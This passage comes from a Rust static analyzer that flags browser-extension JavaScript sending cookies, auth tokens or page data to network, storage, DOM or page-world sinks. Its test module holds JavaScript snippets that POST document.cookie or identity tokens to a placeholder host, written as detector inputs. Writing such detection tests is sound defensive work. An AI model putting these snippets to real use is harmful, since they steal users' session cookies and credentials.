                                            if name == "body" {
                                                "request_body"
                                            } else {
                                                "request_headers"
                                            },
                                            value,
                                            json!({"method":method,"api":api}),
                                        ));
                                    }
                                }
                            } else {
                                sinks.push((
                                    RULES[0],
                                    "request_options_unknown",
                                    options,
                                    json!({"api":api}),
                                ));
                            }
                        }
                    }
                }
                let backend = if api.ends_with(".storage.local.set")
                    && matches!(api.split('.').next(), Some("chrome" | "browser"))
                {
                    Some("chrome_local")
                } else if api.ends_with(".storage.sync.set")
                    && matches!(api.split('.').next(), Some("chrome" | "browser"))
                {
                    Some("chrome_sync")
                } else if api.ends_with(".storage.session.set")
                    && matches!(api.split('.').next(), Some("chrome" | "browser"))
                {
                    Some("chrome_session")
                } else if api == "localStorage.setItem" {
                    Some("local_storage")
                } else if api == "sessionStorage.setItem" {
                    Some("session_storage")
                } else {
                    None
                };
                if let Some(backend) = backend {
                    if let Some(data) =
                        args.named_child(if api.ends_with("setItem") { 1 } else { 0 })
                    {
                        sinks.push((RULES[1], "storage", data, json!({"backend":backend})));
                    }
                }
                if (content || in_main) && field(callee, "object").is_some_and(|r| walker.dom(r, 0))
                {
                    let arg = match method.as_str() {
                        "setAttribute" => Some((1, "dom_attribute")),
                        "append" | "appendChild" | "replaceChildren" => Some((0, "dom_append")),
                        _ => None,
                    };
                    if let Some((position, kind)) = arg {
                        if let Some(data) = args.named_child(position) {
                            sinks.push((RULES[2], kind, data, json!({"method":method})));
                        }
                    }
                }
                if (content || in_main)
                    && matches!(api.as_str(), "postMessage" | "window.postMessage")
                {
                    if let Some(data) = args.named_child(0) {
                        sinks.push((RULES[2], "page_message", data, json!({})));
                    }
                }
                if in_main
                    && matches!(
                        api.as_str(),
                        "JSON.stringify"
                            | "postMessage"
                            | "navigator.sendBeacon"
                            | "fetch"
                            | "Object.assign"
                    )
                {
                    for position in if api == "Object.assign" {
                        1..2
                    } else {
                        0..args.named_child_count().min(2)
                    } {
                        if let Some(data) = args.named_child(position) {
                            sinks.push((
                                RULES[3],
                                "page_callable",
                                data,
                                json!({"api":api,"argument":position}),
                            ));
                        }
                    }
                }
            }
            for (rule, kind, input, details) in sinks {
                let count = checked.entry(rule).or_default();
                *count += 1;
                if *count > 256 {
                    walker.limited = true;
                    *unknown.entry(rule).or_default() += 1;
                    continue;
                }
                walker.local_budget = 128;
                let mut flow = walker.trace(input, 0, &mut HashSet::new(), &HashMap::new());
                if self.truncated {
                    flow.gaps.insert("lexical_index_incomplete".into());
                }
                if self.escaped_names {
                    flow.gaps
                        .insert("escaped_identifier_ownership_unresolved".into());
                }
                if self.direct_dynamic_eval {
                    flow.gaps.insert("dynamic_name_access".into());
                }
                let mut value_model_gaps = BTreeSet::new();
                let ownership = if !flow.gaps.is_empty() {
                    let graph = self.routes.get_or_init(|| routes::Routes::new(self));
                    let control = graph.value_control(self, input, &walker.source_map);
                    let closed_literals = !self.truncated
                        && !self.escaped_names
                        && !self.root.has_error()
                        && !self.direct_dynamic_eval
                        && control["truncated"] == false
                        && control["source_evidence_truncated"] == false
                        && control["api_evidence_truncated"] == false
                        && control["open_boundaries"]
                            .as_array()
                            .is_some_and(Vec::is_empty)
                        && control["source_kinds"] == json!(["packaged_literal"]);
                    if closed_literals
                        && flow.sources.is_empty()
                        && !self.truncated
                        && !self.root.has_error()
                    {
                        value_model_gaps = std::mem::take(&mut flow.gaps);
                    }
                    json!({"model_version":"sink-input-ownership-v1","source_kinds":control["source_kinds"],"sources":control["sources"],"open_boundaries":control["open_boundaries"],"truncated":control["truncated"],"evidence_truncated":control["source_evidence_truncated"],"states_visited":control["states_visited"],"contexts_created":control["contexts_created"],"packaged_literals_only":closed_literals})
                } else {
                    Value::Null
                };
                if !flow.gaps.is_empty() {
                    *unknown.entry(rule).or_default() += 1;
                }
                let trace_id = format!(
                    "{:x}",
                    Sha256::digest(
                        format!(
                            "{source_hash}\0{path}\0{rule}\0{}:{}\0{}:{}",
                            node.start_byte(),
                            node.end_byte(),
                            input.start_byte(),
                            input.end_byte()
                        )
                        .as_bytes()
                    )
                );
                input_audit.push(json!({"trace_id":trace_id,"rule":rule,"sink":[node.start_byte(),node.end_byte()],"input":[input.start_byte(),input.end_byte()],"kind":kind,"gaps":flow.gaps,"value_model_gaps":value_model_gaps,"ownership":ownership,"sources":flow.sources,"op":flow.ir["op"]}));
                if flow.sources.is_empty() {
                    continue;
                }
                if matches!(rule, "sensitive_dom" | "sensitive_page_objects")
                    && flow.sources.iter().all(|s| {
                        matches!(
                            s.as_str(),
                            "document_cookie" | "page_location" | "page_input"
                        )
                    })
                {
                    *page_readable.entry(rule).or_default() += 1;
                    continue;
                }
                *matched.entry(rule).or_default() += 1;
                let count = retained.entry(rule).or_default();
                if *count >= 4 {
                    walker.limited = true;
                    continue;
                }
                *count += 1;
                let mut finding = finding(rule, path, node);
                let mut details = details;
                if kind == "dom_append" {
                    let mut value = &flow.ir;
                    while value["op"] == "alias" {
                        value = &value["inputs"][0];
                    }
                    details["text_node"] = json!(value["op"] == "text_node");
                }
                let sink = json!({"kind":kind,"range":[node.start_byte(),node.end_byte()],"details":details,"execution_world":if in_main{"MAIN"}else if content{"content_script"}else{"not_established"}});
                finding.validation = json!({"status":"awaiting_runtime","method":"bounded lexical source-to-sink dependency trace","analyzed_text_sha256":source_hash,
                    "expression":text(node,self.source).chars().take(280).collect::<String>(),"reason":"A possible sensitive-value dependency was traced. Execution, sensitivity of real values and authorization remain unconfirmed.",
                    "data_flow":{"model_version":MODEL,"sources":flow.sources,"gaps":flow.gaps,"original_execution_observed":false},
                    "recipe":{"kind":"owasp_data_flow","scope":"Source-bound data recipe with synthetic canaries and native primitive controls; no original caller execution is inferred.","model_version":MODEL,"value":flow.ir,"sink":sink,"gaps":flow.gaps}});
                findings.push(finding);
            }
        }
        let checks=RULES.iter().map(|r|(r.to_string(),json!({"inputs_checked":checked.get(r).copied().unwrap_or(0),"unresolved_inputs":unknown.get(r).copied().unwrap_or(0),"matched_paths":matched.get(r).copied().unwrap_or(0),"retained_paths":retained.get(r).copied().unwrap_or(0),"page_readable_source_only":page_readable.get(r).copied().unwrap_or(0)}))).collect::<serde_json::Map<_,_>>();
        let audit_truncated = input_audit.len() < checked.values().sum();
        let summary = json!({"model_version":MODEL,"file":path,"source_sha256":source_hash,"checks":checks,"limited":walker.limited,"parse_errors":self.root.has_error(),"trace_steps":12_000-walker.budget,"main_world_file":main_world,"inputs":input_audit,"input_audit_truncated":audit_truncated,"index":{"truncated":self.truncated,"bindings":self.bindings.len(),"references":self.refs.values().map(Vec::len).sum::<usize>()}});
        (findings, summary)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    fn scan(source: &str, content: bool, main: bool) -> (Vec<SecurityFinding>, Value) {
        let mut parser = tree_sitter::Parser::new();
        parser
            .set_language(&tree_sitter_javascript::LANGUAGE.into())
            .unwrap();
        let tree = parser.parse(source, None).unwrap();
        Index::new(tree.root_node(), source).owasp_data_flows("renamed.js", content, main)
    }
    #[test]
    fn follows_aliases_json_and_pure_return_without_keyword_guesses() {
        let source="const a=document.cookie;const f=(renamed)=>renamed;const b=JSON.stringify({payload:f(a)});fetch('https://example.test/',{method:'POST',body:b});chrome.storage.local.set({captured:a});";
        let (found, _) = scan(source, false, false);
        for rule in ["sensitive_network", "sensitive_storage"] {
            let f = found.iter().find(|f| f.rule_id == rule).unwrap();
            assert_eq!(f.validation["recipe"]["gaps"], json!([]));
            assert_eq!(
                f.validation["data_flow"]["original_execution_observed"],
                false
            );
        }
        let (safe,_)=scan("const password='display preference';fetch('https://example.test/',{method:'POST',body:password});chrome.storage.local.set({theme:'dark'});",false,false);
        assert!(safe.is_empty());
        let (parenthesized, _) = scan(
            "const a=(document.cookie);chrome.storage.local.set({one:a,two:a});",
            false,
            false,
        );
        assert_eq!(parenthesized[0].validation["recipe"]["gaps"], json!([]));
    }
    #[test]
    fn callbacks_and_await_have_documented_source_shapes() {
        let source="chrome.cookies.get({},renamed=>chrome.storage.sync.set({saved:renamed.value}));chrome.identity.getAuthToken({},result=>fetch('https://example.test/',{method:'POST',body:result}));async function run(){const reply=await browser.identity.getAuthToken();document.body.textContent=reply.token;}";
        let (found, _) = scan(source, true, false);
        for rule in ["sensitive_storage", "sensitive_network", "sensitive_dom"] {
            assert!(found.iter().any(|f| f.rule_id == rule), "{rule}");
        }
        assert_eq!(
            scan(
                "chrome.identity.getAuthToken(renamed=>chrome.storage.local.set({saved:renamed}));",
                false,
                false
            )
            .0
            .len(),
            1
        );
    }
    #[test]
    fn shadowed_globals_detached_nodes_and_unused_fetch_fields_are_not_flows() {
        let (found,_)=scan("function run(document){fetch('https://example.test/',{method:'POST',body:document.cookie});}const detached=document.createElement('div');detached.textContent=window.location.href;fetch('https://example.test/',{method:'POST',ignored:document.cookie});",true,false);
        assert!(found.is_empty());
    }
    #[test]
    fn page_object_check_requires_the_same_main_execution_context() {
        let source = "window.secret=document.cookie;";
        assert!(!scan(source, true, false)
            .0
            .iter()
            .any(|f| f.rule_id == "sensitive_page_objects"));
        assert!(!scan(source, true, true)
            .0
            .iter()
            .any(|f| f.rule_id == "sensitive_page_objects"));
        let source="chrome.identity.getAuthToken({},token=>chrome.scripting.executeScript({world:'MAIN',func:renamed=>{window.secret=renamed;document.body.textContent=renamed;},args:[token]}));function other(){window.secret=document.cookie;}";
        let found = scan(source, false, false).0;
        assert_eq!(
            found
                .iter()
                .filter(|f| f.rule_id == "sensitive_page_objects")
                .count(),
            1
        );
        assert!(found.iter().any(|f| f.rule_id == "sensitive_dom"));
        assert!(found
            .iter()
            .all(|f| f.validation["recipe"]["gaps"] == json!([])));
        assert!(scan(
            "chrome.identity.getAuthToken({},v=>window.secret=v);",
            true,
            true
        )
        .0
        .is_empty());
        assert!(scan("chrome.identity.getAuthToken(token=>chrome.scripting.executeScript({world:'MAIN',func:v=>{window.secret=v;},args:[token],args:['public']}));",false,false).0.is_empty());
    }
    #[test]
    fn opaque_transform_writes_and_limits_stay_open() {
        let (found,_)=scan("let data=document.cookie;data='clear';chrome.storage.local.set({data});fetch('https://example.test/',{method:'POST',body:encrypt(document.cookie)});",false,false);
        assert_eq!(found.len(), 2);
        assert!(found.iter().all(|f| !f.validation["recipe"]["gaps"]
            .as_array()
            .unwrap()
            .is_empty()));
        let source = (0..400)
            .map(|_| "fetch('https://example.test/',{method:'POST',body:document.cookie});")
            .collect::<String>();
        let (found, summary) = scan(&source, false, false);
        assert_eq!(summary["limited"], true);
        assert_eq!(found.len(), 4);
        assert!(
            summary["checks"]["sensitive_network"]["matched_paths"]
                .as_u64()
                .unwrap()
                > 4
        );
    }
    #[test]
    fn sparse_arrays_and_object_alias_mutation_cannot_validate_a_projection() {
        for source in [
            "const a=[,,document.cookie];chrome.storage.local.set({saved:a[0]});",
            "const a={saved:document.cookie};const b=a;b.saved='public';chrome.storage.local.set(a);",
            "const a={saved:document.cookie};change(a);chrome.storage.local.set(a);",
        ] {let (found,_)=scan(source,false,false);assert!(!found.is_empty());assert!(found.iter().all(|f|!f.validation["recipe"]["gaps"].as_array().unwrap().is_empty()),"{source}");}
    }
    #[test]
    fn overwritten_or_unselected_fields_do_not_feed_the_sink() {
        for source in [
            "fetch('https://example.test/',{method:'POST',body:document.cookie,body:'public'});",
            "const row={public:'safe',private:document.cookie};fetch('https://example.test/',{method:'POST',body:row.public});",
            "const safe='public';chrome.storage.local.set({safe:document.cookie,safe});",
            "chrome.storage.local.set({private:document.cookie,private:'public'});",
        ] {assert!(scan(source,false,false).0.is_empty(),"{source}");}
        assert!(scan(
            "document.body.textContent=document.cookie;window.secret=document.cookie;",
            true,
            true
        )
        .0
        .is_empty());
    }
    #[test]
    fn computed_keys_templates_and_alternatives_retain_all_dependencies() {
        let (found,coverage)=scan("let renamed='saved';const choice=flag?document.cookie:'public';chrome.storage.local.set({[renamed]:`${choice}:tail`});",false,false);
        assert_eq!(found.len(), 1);
        assert_eq!(found[0].validation["recipe"]["gaps"], json!([]));
        assert_eq!(
            coverage["checks"]["sensitive_storage"]["unresolved_inputs"],
            0
        );
        let (found, _) = scan(
            "const key=document.cookie;chrome.storage.local.set({[key]:'public'});",
            false,
            false,
        );
        assert_eq!(found.len(), 1, "keys themselves may carry sensitive values");
        assert_eq!(found[0].validation["recipe"]["gaps"], json!([]));
        let (found, _) = scan(
            "let key='before';key=pick();chrome.storage.local.set({[key]:document.cookie});",
            false,
            false,
        );
        assert!(!found[0].validation["recipe"]["gaps"]
            .as_array()
            .unwrap()
            .is_empty());
        let (found, _) = scan(
            "chrome.storage.local.set({[unknownKey]:document.cookie,saved:'public'});",
            false,
            false,
        );
        assert!(!found[0].validation["recipe"]["gaps"]
            .as_array()
            .unwrap()
            .is_empty());
    }
    #[test]
    fn provider_overflow_is_local_and_unknown_callers_remain_open() {
        let unrelated = (0..18).map(|_| "unrelated('value');").collect::<String>();
        let source=format!("(()=>{{'use strict';function unrelated(v){{return v;}}{unrelated}chrome.storage.local.set({{saved:'public'}});}})();");
        assert_eq!(scan(&source, false, false).1["limited"], false);
        let source=format!("(()=>{{'use strict';function unrelated(v){{chrome.storage.local.set({{saved:v}});}}{unrelated}}})();");
        let coverage = scan(&source, false, false).1;
        assert_eq!(coverage["limited"], true);
        assert_eq!(
            coverage["checks"]["sensitive_storage"]["unresolved_inputs"],
            1
        );
    }
    #[test]
    fn closed_compiler_enums_resolve_but_aliases_and_writes_do_not() {
        let prefix="(()=>{'use strict';var renamed;!function(x){x.START='START',x.DONE='DONE'}(renamed||(renamed={}));";
        let suffix = "chrome.storage.local.set({['session']:renamed.START});})();";
        let (_, coverage) = scan(&format!("{prefix}{suffix}"), false, false);
        assert_eq!(
            coverage["checks"]["sensitive_storage"]["unresolved_inputs"], 0,
            "{coverage}"
        );
        for extra in [
            "renamed.START=other;",
            "const alias=renamed;alias.START=other;",
            "unknown(renamed);",
        ] {
            let (_, coverage) = scan(&format!("{prefix}{extra}{suffix}"), false, false);
            assert_eq!(
                coverage["checks"]["sensitive_storage"]["unresolved_inputs"], 1,
                "{extra}: {coverage}"
            );
        }
    }
    #[test]
    fn callback_parameter_writes_and_escaped_objects_are_not_replayed_as_the_original_value() {
        for source in [
            "chrome.cookies.get({},value=>{value={value:'public'};chrome.storage.local.set({saved:value.value});});",
            "chrome.cookies.get({},value=>{value.value='public';chrome.storage.local.set({saved:value.value});});",
            "chrome.cookies.get({},function(value){arguments[0]={value:'public'};chrome.storage.local.set({saved:value.value});});",
        ] {
            let(found,_)=scan(source,false,false);
            assert_eq!(found.len(),1,"{source}");
            assert!(!found[0].validation["recipe"]["gaps"].as_array().unwrap().is_empty(),"{source}");
        }
    }
    #[test]
    fn ownership_walks_read_object_values_and_keep_class_field_candidates_scoped() {
        let (_, coverage) = scan(
            "const key=unknownKey;chrome.storage.local.set({[key]:document.cookie});",
            false,
            false,
        );
        let ownership = &coverage["inputs"][0]["ownership"];
        assert!(
            ownership["source_kinds"]
                .as_array()
                .unwrap()
                .contains(&json!("document_or_window_dependency")),
            "{coverage}"
        );
        let source="(()=>{'use strict';class Other{constructor(){this.endpoint='other-class-value';}}class Client{constructor(url){this.endpoint=url;}send(){fetch(this.endpoint);}}new Client('https://expected.test/').send();})();";
        let (_, coverage) = scan(source, false, false);
        let ownership = &coverage["inputs"][0]["ownership"];
        let details = ownership.to_string();
        assert!(details.contains("expected.test"), "{coverage}");
        assert!(!details.contains("other-class-value"), "{coverage}");
        assert!(
            ownership["open_boundaries"]
                .as_array()
                .unwrap()
                .iter()
                .any(|b| b.as_str().is_some_and(|b| b.contains("Class-field"))),
            "{coverage}"
        );
        assert_eq!(
            coverage["checks"]["sensitive_network"]["unresolved_inputs"],
            1
        );
    }
    #[test]
    fn escaped_shadowing_and_with_scopes_never_close_a_value_trace() {
        for source in [
            "const name='public';function run(){const \\u006eame=document.cookie;chrome.storage.local.set({saved:name});}",
            "const name=document.cookie;with({name:'public'}){chrome.storage.local.set({saved:name});}",
        ]{
            let (_,coverage)=scan(source,false,false);
            assert_eq!(coverage["checks"]["sensitive_storage"]["unresolved_inputs"],1,"{coverage}");
        }
    }
}
